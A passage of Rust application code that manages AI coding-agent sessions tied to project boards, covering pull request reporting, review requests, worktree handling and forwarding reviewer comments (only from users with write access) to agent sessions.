                    self.push_toast(ToastKind::Err, title, Some(message.into()), cx);
                }
                None
            }
        };
        if reply_url.is_none() && report_url.is_none() {
            return;
        }
        let review = record.review.get_or_insert_with(ReviewRound::default);
        review.reply_url = reply_url.or(review.reply_url.take());
        review.report_url.clone_from(&report_url);
        let branch = branch.unwrap_or_default();
        let saved = self.save_any_record(&project_id, path.as_deref(), &branch, record.clone(), cx);
        if let Err(err) = saved {
            eprintln!("warning: couldn't record the review round: {err}");
        }
        if report_url.is_some() {
            self.announce_pull_request(&pr, &record, path.as_deref(), "updated for", cx);
        }
    }

    fn read_pull_request(
        &mut self,
        record: &WorktreeDispatch,
        branch: String,
        comments_from: Option<String>,
        cx: &mut Context<Self>,
    ) {
        let item_id = record.item_id.clone();
        let repository = record.repository.clone();
        let kind = record.kind;
        let content_id = record.content_id.clone();
        let known = fresh_access(&self.board.dispatch.access);
        let api = self.board_api(&record.board_url);
        let started = Instant::now();
        cx.spawn(async move |this, cx| {
            let (branch, result, checked) = cx
                .background_spawn(async move {
                    let api = match api {
                        Ok(api) => api,
                        Err(err) => return (branch, Err(anyhow::anyhow!(err)), Vec::new()),
                    };
                    let found = match kind {
                        ItemKind::PullRequest => api.pull_request(&content_id),
                        ItemKind::Issue | ItemKind::Draft => {
                            api.pull_requests(&repository, &branch).map(round_pull_request)
                        }
                    };
                    let mut checked = Vec::new();
                    if let (Ok(Some(pr)), Some(since)) = (&found, &comments_from) {
                        let comments = new_comments(pr, since);
                        for login in comments.iter().filter_map(|c| c.author.as_deref()) {
                            let api = api.as_ref();
                            check_write_access(api, &repository, login, &known, &mut checked);
                        }
                    }
                    (branch, found, checked)
                })
                .await;
            let _ = this.update(cx, |this, cx| {
                this.board.dispatch.keep_access(checked);
                let Some(watch) = this.board.dispatch.watches.get_mut(&item_id) else {
                    return;
                };
                watch.reading = false;
                watch.read_at = Some(started);
                match result {
                    Ok(found) => {
                        watch.pull_request = found;
                        watch.read_ok_at = Some(started);
                    }
                    Err(err) => {
                        eprintln!("warning: couldn't read the pull request on {branch}: {err:#}")
                    }
                }
                cx.notify();
            });
        })
        .detach();
    }

    fn report_pull_request(
        &mut self,
        record: &WorktreeDispatch,
        pr: PullRequest,
        cx: &mut Context<Self>,
    ) {
        let item_id = record.item_id.clone();
        let content_id = record.content_id.clone();
        let body = pull_request_comment(&pr, record.round, record.kind);
        let api = self.board_api(&record.board_url);
        if let Some(watch) = self.board.dispatch.watches.get_mut(&item_id) {
            watch.reporting = true;
            watch.report_error = None;
        }
        cx.notify();
        cx.spawn(async move |this, cx| {
            let result = cx
                .background_spawn(async move {
                    api?.add_comment(&content_id, &body).map_err(|err| format!("{err:#}"))
                })
                .await;
            let _ = this.update(cx, |this, cx| this.finish_report(&item_id, pr, result, cx));
        })
        .detach();
    }

    fn finish_report(
        &mut self,
        item_id: &str,
        pr: PullRequest,
        result: Result<NewComment, String>,
        cx: &mut Context<Self>,
    ) {
        let Some(watch) = self.board.dispatch.watches.get_mut(item_id) else {
            return;
        };
        watch.reporting = false;
        let comment = match result {
            Ok(comment) => comment,
            Err(message) => {
                watch.report_error = Some((Instant::now(), message.clone()));
                let title = format!("Couldn't report PR #{} on the issue", pr.number);
                self.log_dispatch_error(item_id, &title, &message, cx);
                self.push_toast(ToastKind::Err, title, Some(message.into()), cx);
                return;
            }
        };
        let posted = PostedPullRequest {
            number: pr.number,
            url: pr.url.clone(),
            comment_url: comment.url,
            in_review: false,
            reported_at: Some(comment.created_at),
        };
        self.keep_posted(item_id, posted, cx);
        let Some((_, path, _, record)) = self.dispatch_record(item_id, cx) else {
            return;
        };
        self.announce_pull_request(&pr, &record, path.as_deref(), "for", cx);
    }

    fn announce_pull_request(
        &mut self,
        pr: &PullRequest,
        record: &WorktreeDispatch,
        path: Option<&Path>,
        relation: &str,
        cx: &mut Context<Self>,
    ) {
        let subject = match record.kind {
            ItemKind::PullRequest => format!("PR #{} updated", pr.number),
            ItemKind::Issue | ItemKind::Draft => {
                format!("PR #{} {relation} #{}", pr.number, record.number)
            }
        };
        let (kind, toast, title, detail) = if pr.is_draft {
            let detail = match record.kind {
                ItemKind::PullRequest => "It moves to In review once it is marked ready.",
                ItemKind::Issue | ItemKind::Draft => {
                    "Test it by hand, then mark it ready for review."
                }
            };
            (
                NotificationKind::SessionWaiting,
                ToastKind::Info,
                format!("Draft {subject}"),
                detail.to_string(),
            )
        } else {
            (
                NotificationKind::SessionReady,
                ToastKind::Ok,
                subject,
                record.title.clone(),
            )
        };
        self.push_toast(toast, title.clone(), Some(detail.clone().into()), cx);
        let bell_target = match path {
            Some(path) => self.bell_target_at(path, record.agent.as_deref()),
            None => Some(NotificationTarget::BoardItem {
                board_url: record.board_url.clone(),
                item_id: record.item_id.clone(),
            }),
        };
        if pr.is_draft {
            self.ring_away(Attention::NeedsYou, kind, title, detail, bell_target, cx);
        } else {
            self.push_notification(kind, title, detail, bell_target, cx);
        }
        cx.notify();
    }

    /// Save the reported pull request on its record; it stays in memory when that fails.
    fn keep_posted(&mut self, item_id: &str, posted: PostedPullRequest, cx: &mut Context<Self>) {
        let saved = match self.dispatch_record(item_id, cx) {
            Some((project_id, path, branch, mut record)) => {
                record.pull_request = Some(posted.clone());
                let branch = branch.unwrap_or_default();
                self.save_any_record(&project_id, path.as_deref(), &branch, record, cx)
            }
            None => Err("the worktree is gone".to_string()),
        };
        if let Err(err) = &saved {
            eprintln!("warning: couldn't record the pull request: {err}");
        }
        if let Some(watch) = self.board.dispatch.watches.get_mut(item_id) {
            watch.reported = saved.is_err().then_some(posted);
        }
    }

    fn move_to_in_review(&mut self, record: &WorktreeDispatch, cx: &mut Context<Self>) {
        let item_id = record.item_id.clone();
        let Some((board, column)) = self.column_target(&record.board_url, ColumnRole::InReview)
        else {
            if let Some(watch) = self.board.dispatch.watches.get_mut(&item_id) {
                watch.moving = false;
            }
            return;
        };
        let number = record.number;
        let api = self.board_api(&record.board_url);
        cx.spawn(async move |this, cx| {
            let moved_id = item_id.clone();
            let result = cx
                .background_spawn(async move {
                    api?.move_item(&board, &moved_id, &column).map_err(|err| format!("{err:#}"))
                })
                .await;
            let _ = this.update(cx, |this, cx| this.finish_move(&item_id, number, result, cx));
        })
        .detach();
    }

    fn finish_move(
        &mut self,
        item_id: &str,
        number: u32,
        result: Result<(), String>,
        cx: &mut Context<Self>,
    ) {
        let Some(watch) = self.board.dispatch.watches.get_mut(item_id) else {
            return;
        };
        watch.moving = false;
        if let Err(message) = result {
            watch.move_error = Some((Instant::now(), message.clone()));
            let title = format!("Couldn't move #{number} to In review");
            self.log_dispatch_error(item_id, &title, &message, cx);
            self.push_toast(ToastKind::Err, title, Some(message.into()), cx);
            return;
        }
        watch.move_error = None;
        let moved = watch.pull_request.clone().filter(|pr| pr.state == PullRequestState::Open);
        let reported = watch.reported.clone();
        let posted = self
            .dispatch_record(item_id, cx)
            .and_then(|(_, _, _, record)| record.pull_request)
            .or(reported);
        if let Some(posted) = posted {
            self.keep_posted(item_id, PostedPullRequest { in_review: true, ..posted }, cx);
        }
        if let Some(pr) = moved {
            self.ask_reviewers(item_id, &pr, cx);
        }
        self.refresh_boards(cx);
        cx.notify();
    }

    fn review_request(
        &self,
        (project_id, record): (&str, &WorktreeDispatch),
        pr: &PullRequest,
        cx: &App,
    ) -> Option<ReviewRequest> {
        if record.kind == ItemKind::PullRequest {
            return None;
        }
        let project = self.current_projects(cx).project(project_id)?;
        let author = pr.author.as_deref().unwrap_or_default();
        let request = project.dispatch.review_request(&record.repository, author);
        Some(request).filter(|request| !request.is_empty())
    }

    fn ask_reviewers(&mut self, item_id: &str, pr: &PullRequest, cx: &mut Context<Self>) {
        let Some((project_id, _, _, record)) = self.dispatch_record(item_id, cx) else {
            return;
        };
        let Some(request) = self.review_request((&project_id, &record), pr, cx) else {
            return;
        };
        let api = self.board_api(&record.board_url);
        let (repository, number) = (record.repository, pr.number);
        let (board_url, item_number) = (record.board_url, record.number);
        cx.spawn(async move |this, cx| {
            let result = cx
                .background_spawn(async move {
                    api?.request_reviews(&repository, number, &request)
                        .map_err(|err| format!("{err:#}"))
                })
                .await;
            if let Err(message) = result {
                let _ = this.update(cx, |this, cx| {
                    let title = format!("Couldn't ask for a review of PR #{number}");
                    this.log_item_error((&board_url, item_number), &title, &message);
                    this.push_toast(ToastKind::Err, title, Some(message.into()), cx);
                });
            }
        })
        .detach();
    }

    pub(super) fn project_agent(&self, project: &Project) -> Option<AgentProfile> {
        project
            .default_agent_id
            .as_deref()
            .and_then(|id| self.agent_registry.get_by_id(id))
            .or_else(|| self.agent_registry.get_default())
            .cloned()
    }

    fn round_agent(&self, project: &Project, round: Round) -> Option<AgentProfile> {
        let set = project.dispatch.agent(round).and_then(|id| self.agent_registry.get_by_id(id));
        set.filter(|profile| takes_a_task(profile))
            .cloned()
            .or_else(|| self.project_agent(project))
    }

    fn pinned_agent(&self, record: &WorktreeDispatch) -> Option<AgentProfile> {
        let pinned = record.agent.as_deref().and_then(|id| self.agent_registry.get_by_id(id));
        pinned.filter(|profile| takes_a_task(profile)).cloned()
    }

    fn round_agent_of(&self, project_id: &str, round: Round, cx: &App) -> Option<AgentProfile> {
        let project = self.current_projects(cx).project(project_id)?;
        self.round_agent(project, round)
    }

    pub(crate) fn round_agents(
        &self,
        project: &Project,
    ) -> (Vec<(String, String)>, Option<String>) {
        let choices = self
            .agent_registry
            .get_all()
            .iter()
            .filter(|profile| takes_a_task(profile))
            .map(|profile| (profile.id.clone(), profile.display_name.clone()))
            .collect();
        (choices, self.project_agent(project).map(|profile| profile.display_name))
    }

    pub(crate) fn open_dispatch_tab(
        &mut self,
        board_url: &str,
        item_id: &str,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        let Some((project_id, path, branch, record)) = self
            .dispatch_records(cx)
            .into_iter()
            .find(|(_, _, _, r)| r.board_url == board_url && r.item_id == item_id)
        else {
            return;
        };
        let Some(path) = path else {
            let detail = "Another item took its worktree, or the worktree is gone. Its next \
                          round, repair or reply takes a worktree again.";
            self.push_toast(ToastKind::Info, "It holds no worktree now", Some(detail.into()), cx);
            return;
        };
        if !path.is_dir() {
            let folder = path.file_name().unwrap_or(path.as_os_str()).to_string_lossy();
            let detail = format!("Its worktree folder {folder} is gone.");
            let item = (record.board_url.as_str(), record.number);
            self.log_item_error(item, "Can't open its session", &detail);
            self.push_toast(ToastKind::Err, "Can't open its session", Some(detail.into()), cx);
            return;
        }
        self.show_workspace(cx);
        if let Some((group, tab)) = self.round_tab_at(&path, record.agent.as_deref()) {
            self.activate_tab(group, tab, window, cx);
            return;
        }
        if self.tabs_on(&path).is_empty() && self.focus_or_reopen(&path, window, cx) {
            return;
        }
        let Some(project) = self.current_projects(cx).project(&project_id).cloned() else {
            return;
        };
        let pinned = self.pinned_agent(&record);
        let profile = pinned.or_else(|| self.round_agent(&project, record.round));
        let auto_type = profile.as_ref().and_then(codescope_core::build_new_session_auto_type);
        let mut title = codescope_core::TabTitle::project(project.name);
        if let Some(branch) = branch.as_deref() {
            title.set_branch(branch);
        }
        self.spawn_tab_in(
            Some(path),
            Some(title),
            auto_type.map(Into::into),
            profile.map(|profile| profile.id.into()),
            None,
            None,
            window,
            cx,
        );
    }

    /// Ask whether to start fork pull request `item_id` on its last move, and start it on yes.
    pub(crate) fn confirm_fork_start(
        &mut self,
        item_id: &str,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        let found = self.board.reads_by_url.values().find_map(|read| {
            let (board, triggers) = (read.last_good.as_ref()?, read.triggers.as_ref()?);
            let item = board.items.iter().find(|item| item.id == item_id)?;
            let content_id = item.content_id.as_ref()?;
            let head = triggers.heads.get(content_id)?.clone();
            let moved_at = triggers.changes.get(content_id)?.created_at.clone();
            Some((item.number?, head, moved_at))
        });
        let Some((number, head, moved_at)) = found else {
            return;
        };
        let (title, message, detail) = fork_warning(number, &head);
        let spec = ConfirmSpec::confirm(title, message)
            .with_detail(detail)
            .with_confirm_label("Start")
            .with_cancel_label("Not now");
        let answer = self.open_confirm_dialog(spec, window, cx);
        let item_id = item_id.to_string();
        cx.spawn_in(window, async move |this, cx| {
            if !answer.await.unwrap_or(false) {
                return;
            }
            let _ = this.update_in(cx, |this, window, cx| {
                this.board.dispatch.fork_confirmed.insert(item_id, moved_at);
                this.run_dispatch(window, cx);
                cx.notify();
            });
        })
        .detach();
    }

    fn start_held_move(&mut self, item_id: &str, window: &mut Window, cx: &mut Context<Self>) {
        let state = &mut self.board.dispatch;
        let Some(moved_at) = state.startable.remove(item_id) else {
            return;
        };
        state.started.insert(item_id.to_string(), moved_at);
        self.run_dispatch(window, cx);
        cx.notify();
    }

    /// Do what the button of `action` on the card or drawer of `item_id` does.
    pub(crate) fn take_card_action(
        &mut self,
        action: CardAction,
        item_id: &str,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        match action {
            CardAction::Decide => self.open_decide_dialog(item_id, window, cx),
            CardAction::ReadyForReview => self.ready_for_review(item_id, cx),
            CardAction::StartFromFork => self.confirm_fork_start(item_id, window, cx),
            CardAction::StartHeldMove => self.start_held_move(item_id, window, cx),
            CardAction::PickProject => self.open_pick_project_dialog(item_id, window, cx),
            CardAction::CloneAndStart => self.open_clone_start_dialog(item_id, window, cx),
            CardAction::TryAgain => self.try_start_again(item_id, window, cx),
        }
    }

    /// Start the round whose start failed again, on the same move, counted as the user's own as
    /// *Start* counts it.
    fn try_start_again(&mut self, item_id: &str, window: &mut Window, cx: &mut Context<Self>) {
        let state = &mut self.board.dispatch;
        let Some(failed) = state.failed.remove(item_id) else {
            return;
        };
        state.retried.remove(item_id);
        state.started.insert(item_id.to_string(), failed.trigger_at);
        self.run_dispatch(window, cx);
        cx.notify();
    }

    /// Start the item of `pick` with the project picked for it, kept for its repository on the
    /// board when the user asked for that.
    pub(crate) fn pick_project(
        &mut self,
        pick: ProjectPick,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        let ProjectPick { board_url, item_id, repository, project_id, for_board } = pick;
        if for_board {
            let saved = Settings::update(self.paths_ref(), |settings| {
                if let Some(board) = settings.boards.iter_mut().find(|b| b.url == board_url) {
                    board.pick_project(&repository, &project_id);
                }
            });
            match saved {
                Ok(settings) => self.apply_settings(settings, cx),
                Err(err) => {
                    let what = "Couldn't remember the project for this board";
                    let message = format!("{err:#}");
                    self.log_dispatch_error(&item_id, what, &message, cx);
                    self.push_toast(ToastKind::Err, what, Some(message.into()), cx);
                }
            }
        }
        self.board.dispatch.project_picked.insert(item_id, project_id);
        self.run_dispatch(window, cx);
        cx.notify();
    }

    /// Mark the draft pull request of `item_id` ready for review; the next watch moves the item
    /// to In review.
    pub(crate) fn ready_for_review(&mut self, item_id: &str, cx: &mut Context<Self>) {
        let api = match self.dispatch_record(item_id, cx) {
            Some((.., record)) => self.board_api(&record.board_url),
            None => Err("the dispatch is gone".to_string()),
        };
        let Some(watch) = self.board.dispatch.watches.get_mut(item_id) else {
            return;
        };
        let draft = watch
            .pull_request
            .clone()
            .filter(|pr| pr.is_draft && pr.state == PullRequestState::Open);
        let Some(pr) = draft.filter(|_| !watch.marking_ready) else {
            return;
        };
        watch.marking_ready = true;
        cx.notify();
        let item_id = item_id.to_string();
        cx.spawn(async move |this, cx| {
            let id = pr.id.clone();
            let result = cx
                .background_spawn(async move {
                    api?.mark_ready(&id).map_err(|err| format!("{err:#}"))
                })
                .await;
            let _ = this.update(cx, |this, cx| {
                this.finish_ready_for_review(&item_id, pr, result, cx);
            });
        })
        .detach();
    }

    fn finish_ready_for_review(
        &mut self,
        item_id: &str,
        pr: PullRequest,
        result: Result<(), String>,
        cx: &mut Context<Self>,
    ) {
        let Some(watch) = self.board.dispatch.watches.get_mut(item_id) else {
            return;
        };
        watch.marking_ready = false;
        if let Err(message) = result {
            let title = format!("Couldn't mark PR #{} ready for review", pr.number);
            self.log_dispatch_error(item_id, &title, &message, cx);
            self.push_toast(ToastKind::Err, title, Some(message.into()), cx);
            return;
        }
        let ready = PullRequest {
            is_draft: false,
            ..pr
        };
        watch.pull_request = Some(ready.clone());
        let record = self.dispatch_record(item_id, cx);
        let role = record.as_ref().and_then(|(_, _, _, r)| self.item_role(&r.board_url, item_id));
        let asks = record
            .and_then(|(project_id, _, _, r)| self.review_request((&project_id, &r), &ready, cx));
        let detail = moves_to_in_review(&ready, role).then(|| match asks {
            Some(request) => {
                format!("It moves to In review and asks {} for a review.", request.names())
            }
            None => "It moves to In review.".to_string(),
        });
        let title = format!("PR #{} is ready for review", ready.number);
        self.push_toast(ToastKind::Ok, title, detail.map(SharedString::from), cx);
        self.watch_pull_requests(cx);
        cx.notify();
    }

    pub(crate) fn run_handovers(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        let watches = &self.board.dispatch.watches;
        let records: Vec<_> = self
            .dispatch_records(cx)
            .into_iter()
            .filter(|(_, _, _, r)| watches.get(&r.item_id).is_some_and(|w| takes_handovers(r, w)))
            .collect();
        let parked_before = self.board.dispatch.pool_waits.clone();
        for (project_id, path, branch, record) in records {
            let Some(branch) = branch else {
                continue;
            };
            let Some(path) = path else {
                self.hand_over_parked(&project_id, &branch, record, window, cx);
                continue;
            };
            self.board.dispatch.pool_waits.remove(&record.item_id);
            let here = path.to_string_lossy();
            let taken = self.board.dispatch.taking.iter().any(|(item_id, taking)| {
                *item_id != record.item_id && paths_match(&taking.to_string_lossy(), &here)
            });
            if taken {
                continue;
            }
            let place = (project_id.as_str(), path.as_path(), branch.as_str());
            let mut working = SessionOf {
                agent: record.agent.clone(),
                working: None,
            };
            let record = self.forward_comments(place, record, &mut working, window, cx);
            self.run_repair(place, &record, &mut working, window, cx);
        }
        if self.board.dispatch.pool_waits != parked_before {
            cx.notify();
        }
    }

    /// For a dispatch whose pool worktree went to another item: once a repair or comments are due,
    /// take a pool worktree back, so a later pass hands them over there; a repair no longer due
    /// is forgotten.
    fn hand_over_parked(
        &mut self,
        project_id: &str,
        branch: &str,
        record: WorktreeDispatch,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        let mut working = SessionOf {
            agent: record.agent.clone(),
            working: Some(false),
        };
        let forward = self.next_forward(&record, None, &mut working, cx);
        let repair = self.next_repair(&record, None, &mut working, cx);
        if matches!(repair, Some((_, RepairStep::Clear))) {
            let healthy = WorktreeDispatch {
                repair: None,
                ..record.clone()
            };
            if let Err(err) = self.save_any_record(project_id, None, branch, healthy, cx) {
                eprintln!("warning: couldn't forget the repairs of #{}: {err}", record.number);
            }
        }
        let due = matches!(forward, Some((_, ForwardStep::Forward(_))))
            || matches!(repair, Some((_, RepairStep::Start { .. })));
        if !due {
            self.board.dispatch.pool_waits.remove(&record.item_id);
            return;
        }
        self.take_worktree_back(project_id, branch, record, window, cx);
    }

    /// Take a worktree back for the parked dispatch of `record`, on `branch`: a free one the
    /// project names, or, for a project with none named, a new one of its own.
    fn take_worktree_back(
        &mut self,
        project_id: &str,
        branch: &str,
        record: WorktreeDispatch,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        let item_id = record.item_id.clone();
        if self.board.dispatch.taking.contains_key(&item_id) {
            return;
        }
        let Some(project) = self.current_projects(cx).project(project_id).cloned() else {
            return;
        };
        let remote = projects_for_repository(&self.board.dispatch.remotes, &record.repository)
            .into_iter()
            .find(|(remotes, _)| remotes.project_id == project_id)
            .map(|(_, remote)| remote.to_string());
        let Some(remote) = remote else {
            return;
        };
        let (path, pool) = match &project.dispatch.pool {
            Some(settings) => {
                let last = project
                    .parked
                    .iter()
                    .find(|parked| parked.dispatch.item_id == item_id)
                    .and_then(|parked| parked.worktree.as_deref());
                let named = &settings.worktrees;
                let worktrees = self.pool_worktrees(&project, named, &HashSet::new(), cx);
                let Some((path, pool)) = choose_pool_worktree(&item_id, last, &worktrees) else {
                    if self.board.dispatch.pool_waits.insert(item_id) {
                        cx.notify();
                    }
                    return;
                };
                (path, Some(pool))
            }
            None => {
                let root = PathBuf::from(project.worktree_root_path());
                (root.join(sanitize_branch_to_folder(branch)), None)
            }
        };
        self.board.dispatch.pool_waits.remove(&item_id);
        let processes = if pool.is_some() {
            let processes = self.tab_processes(&path, cx);
            self.close_tabs_on(&path, window, cx);
            processes
        } else {
            Vec::new()
        };
        self.board.dispatch.taking.insert(item_id.clone(), path.clone());
        cx.notify();
        let back = TakeBack {
            project_id: project_id.to_string(),
            repo: PathBuf::from(&project.path),
            path,
            branch: branch.to_string(),
            remote,
            pool,
            settings: project.dispatch.clone(),
            record,
        };
        cx.spawn_in(window, async move |this, cx| {
            cleanup::wait_for_exit(processes, cx).await;
            let taken = on_own_thread(move || {
                let taken = take_back(&back);
                (back, taken)
            })
            .await;
            let _ = this.update(cx, |this, cx| {
                this.board.dispatch.taking.remove(&item_id);
                cx.notify();
                let Some((back, taken)) = taken else {
                    return;
                };
                let log = taken.as_ref().err().and_then(ScriptFailed::log_of).map(PathBuf::from);
                let kept = taken.map_err(|err| format!("{err:#}")).and_then(|()| {
                    this.keep_taken_back(&back, cx)
                });
                if let Err(err) = kept {
                    let record = &back.record;
                    let title = format!("Couldn't take a worktree for #{}", record.number);
                    this.log_board_error(BoardError {
                        board: &record.board_url,
                        number: Some(record.number),
                        what: &title,
                        message: &err,
                        log: log.as_deref(),
                    });
                    this.push_toast(ToastKind::Err, title, Some(err.into()), cx);
                }
            });
        })
        .detach();
    }

    fn keep_taken_back(&mut self, back: &TakeBack, cx: &mut Context<Self>) -> Result<(), String> {
        let (project_id, path) = (back.project_id.as_str(), back.path.to_string_lossy());
        let kept = self.edit_projects(
            |config| {
                if let Some(pool) = &back.pool {
                    if let Some(holder_branch) = &pool.holder_branch {
                        park_dispatch(config, project_id, &path, holder_branch);
                    }
                    if !record_pool_worktree(config, project_id, &path, &back.branch, pool.index) {
                        return Ok(false);
                    }
                }
                let record = back.record.clone();
                Ok(record_dispatch(config, project_id, &path, &back.branch, record))
            },
            cx,
        )?;
        kept.then_some(()).ok_or_else(|| "the project is gone".to_string())
    }

    fn is_working(&self, path: &Path, cx: &App, session: &mut SessionOf) -> bool {
        let agent = session.agent.as_deref();
        *session.working.get_or_insert_with(|| {
            matches!(self.session_at(path, agent, cx), SessionAt::Working | SessionAt::Held(_))
        })
    }

    fn handover_route(
        &self,
        (project_id, path, branch): (&str, &Path, &str),
        (record, message): (&WorktreeDispatch, &str),
        cx: &App,
    ) -> Option<Route> {
        let pinned = self.pinned_agent(record);
        let wanted = pinned.as_ref().map(|profile| profile.id.as_str());
        match self.handover_target(path, wanted, record.session.as_deref(), cx) {
            HandoverTarget::Session(reach) => return Some(Route::Session(reach)),
            HandoverTarget::NewTab => {}
            HandoverTarget::Wait(_) => return None,
        }
        let project = self.current_projects(cx).project(project_id)?;
        let profile = pinned.or_else(|| self.round_agent(project, record.round))?;
        let command = codescope_core::build_new_session_auto_type(&profile)
            .and_then(|launch| launch_with_task(&launch, message))?;
        let mut title = codescope_core::TabTitle::project(project.name.clone());
        title.set_branch(branch);
        Some(Route::Launch(Launch {
            project_id: project_id.to_string(),
            title,
            agent_id: profile.id.clone(),
            command,
        }))
    }

    fn forward_comments(
        &mut self,
        place: (&str, &Path, &str),
        record: WorktreeDispatch,
        working: &mut SessionOf,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) -> WorktreeDispatch {
        let path = place.1;
        let Some((pr, step)) = self.next_forward(&record, Some(path), working, cx) else {
            self.note_forward(&record, path, None, cx);
            return record;
        };
        let note = match step {
            ForwardStep::Nothing => None,
            ForwardStep::Waits(names) => Some(ForwardNote::Waits(names)),
            ForwardStep::Working(names) => Some(ForwardNote::Working(names)),
            ForwardStep::Stopped(names) => Some(ForwardNote::Stopped(names)),
            ForwardStep::PostReply(body) => {
                self.post_forward_reply(&record, &pr, body, cx);
                Some(ForwardNote::Posting)
            }
            ForwardStep::FixReply(problems) => {
                self.fix_forward_reply(&record, path, &problems, cx);
                Some(ForwardNote::FixReply)
            }
            ForwardStep::Forward(comments) => {
                let names = authors(&comments);
                match self.start_forward(place, &record, &pr, &comments, window, cx) {
                    Some(handed) => {
                        self.note_forward(&handed, path, Some(ForwardNote::Working(names)), cx);
                        return handed;
                    }
                    None => Some(ForwardNote::Waits(names)),
                }
            }
        };
        self.note_forward(&record, path, note, cx);
        record
    }

    fn next_forward(
        &mut self,
        record: &WorktreeDispatch,
        path: Option<&Path>,
        working: &mut SessionOf,
        cx: &App,
    ) -> Option<(PullRequest, ForwardStep)> {
        let watch = self.board.dispatch.watches.get(&record.item_id)?;
        let posted = record.pull_request.as_ref().or(watch.reported.as_ref())?;
        let pr = watch.pull_request.clone()?;
        let forwarded = record.forwarded.as_ref();
        let since = round_comments_since(record, posted.reported_at.as_deref()).map(String::from);
        let unreplied = forwarded.is_some_and(|last| last.reply_url.is_none());
        let reply = path.and_then(read_reply).filter(|_| unreplied);
        let open = forwarded.is_some_and(|last| last.is_open(&pr));
        let now = Instant::now();
        let outsider = |login: &str| {
            self.board.dispatch.can_write(&record.repository, login, now) == Some(false)
        };
        let fresh = since.as_deref().is_some_and(|since| {
            new_comments(&pr, since)
                .iter()
                .filter_map(|comment| comment.author.as_deref())
                .any(|login| !outsider(login))
        });
        if !open && reply.is_none() && !fresh {
            return Some((pr, ForwardStep::Nothing));
        }
        let role = self.item_role(&record.board_url, &record.item_id);
        let working = path.is_some_and(|path| self.is_working(path, cx, working));
        let state = &mut self.board.dispatch;
        let watch = state.watches.get_mut(&record.item_id)?;
        let turns = watch.turns;
        watch.forward_follow.look(forwarded.map(|last| last.at.clone()), working, turns);
        let session = watch.forward_follow.session(working, unreplied, watch.read_ok_at);
        let current = watch.read_after_stop();
        let can_write = |login: &str| state.can_write(&record.repository, login, now);
        let facts = ForwardFacts {
            since: since.as_deref(),
            forwarded,
            session,
            reply: reply.as_ref().map(|file| file.reply()),
            role,
        };
        let step = match forward_step(&pr, facts, can_write) {
            ForwardStep::Forward(comments) if !current => ForwardStep::Waits(authors(&comments)),
            step => step,
        };
        Some((pr, step))
    }

    fn start_forward(
        &mut self,
        place: (&str, &Path, &str),
        record: &WorktreeDispatch,
        pr: &PullRequest,
        comments: &[PullRequestComment],
        window: &mut Window,
        cx: &mut Context<Self>,
    ) -> Option<WorktreeDispatch> {
        let (project_id, path, branch) = place;
        let watch = self.board.dispatch.watches.get(&record.item_id);
        let failed_at = watch.and_then(|watch| watch.forward_failed_at);
        if failed_at.is_some_and(|at| at.elapsed() < POST_RETRY) {
            return None;
        }
        let message = forward_message(record.number, comments.len());
        let route = self.handover_route(place, (record, &message), cx)?;
        let names = authors(comments);
        let at = codescope_core::time::now_iso8601();
        let mut handed = WorktreeDispatch {
            forwarded: Some(Forwarded {
                until: comments.last()?.created_at.clone(),
                at: at.clone(),
                authors: names.clone(),
                head: pr.head_oid.clone(),
                reply_url: None,
            }),
            repair: None,
            session: route.session_or(record.session.as_deref()),
            ..record.clone()
        };
        let cli = self.host_for(&record.board_url)?.cli();
        let saved = clear_reply(path)
            .and_then(|()| write_task_file(path, &forward_task(&cli, record, pr, comments)))
            .map_err(|err| format!("{err:#}"))
            .and_then(|()| self.save_record(project_id, path, branch, handed.clone(), cx));
        if let Err(message) = saved {
            if let Some(watch) = self.board.dispatch.watches.get_mut(&record.item_id) {
                watch.forward_failed_at = Some(Instant::now());
            }
            let title = format!("Couldn't hand the comments on #{} to its session", record.number);
            self.log_item_error((&record.board_url, record.number), &title, &message);
            self.push_toast(ToastKind::Err, title, Some(message.into()), cx);
            return None;
        }
        if let Some(watch) = self.board.dispatch.watches.get_mut(&record.item_id) {
            let turns = watch.turns;
            watch.forward_follow.start(at, turns);
            watch.reply_reminder = None;
        }
        let reached = self.deliver(path, route, message, window, cx);
        self.note_session(place, &mut handed, reached, cx);
        let title = format!("{} commented on PR #{}", named(&names), pr.number);
        let detail = format!("Handed to the session of #{}.", record.number);
        self.push_toast(ToastKind::Ok, title, Some(detail.into()), cx);
        Some(handed)
    }

    fn post_forward_reply(
        &mut self,
        record: &WorktreeDispatch,
        pr: &PullRequest,
        body: String,
        cx: &mut Context<Self>,
    ) {
        let Some(handed_at) = record.forwarded.as_ref().map(|last| last.at.clone()) else {
            return;
        };
        let Some(watch) = self.board.dispatch.watches.get_mut(&record.item_id) else {
            return;
        };
        if watch.forward_posting || !retry_due(&watch.forward_post_error) {
            return;
        }
        watch.forward_posting = true;
        cx.notify();
        let item_id = record.item_id.clone();
        let subject = pr.id.clone();
        let number = pr.number;
        let api = self.board_api(&record.board_url);
        cx.spawn(async move |this, cx| {
            let (target, since) = (item_id.clone(), handed_at.clone());
            let posted = cx
                .background_spawn(async move {
                    api.and_then(|api| post_once(api.as_ref(), &target, &subject, &since, &body))
                })
                .await;
            let _ = this.update(cx, |this, cx| {
                this.finish_forward_reply(&item_id, number, &handed_at, posted, cx);
            });
        })
        .detach();
    }

    fn finish_forward_reply(
        &mut self,
        item_id: &str,
        number: u32,
        handed_at: &str,
        posted: Result<String, String>,
        cx: &mut Context<Self>,
    ) {
        let Some(watch) = self.board.dispatch.watches.get_mut(item_id) else {
            return;
        };
        watch.forward_posting = false;
        cx.notify();
        let url = match posted {
            Ok(url) => {
                watch.forward_post_error = None;
                url
            }
            Err(message) => {
                let before = watch.forward_post_error.replace((Instant::now(), message.clone()));
                let title = format!("Couldn't post the reply on PR #{number}");
                if before.as_ref().is_none_or(|(_, before)| *before != message) {
                    self.log_dispatch_error(item_id, &title, &message, cx);
                }
                if before.is_none() {
                    self.push_toast(ToastKind::Err, title, Some(message.into()), cx);
                }
                return;
            }
        };
        let Some((project_id, path, branch, mut record)) = self.dispatch_record(item_id, cx) else {
            return;
        };
        let Some(last) = record.forwarded.as_mut().filter(|last| last.at == handed_at) else {
            return;
        };
        last.reply_url = Some(url);
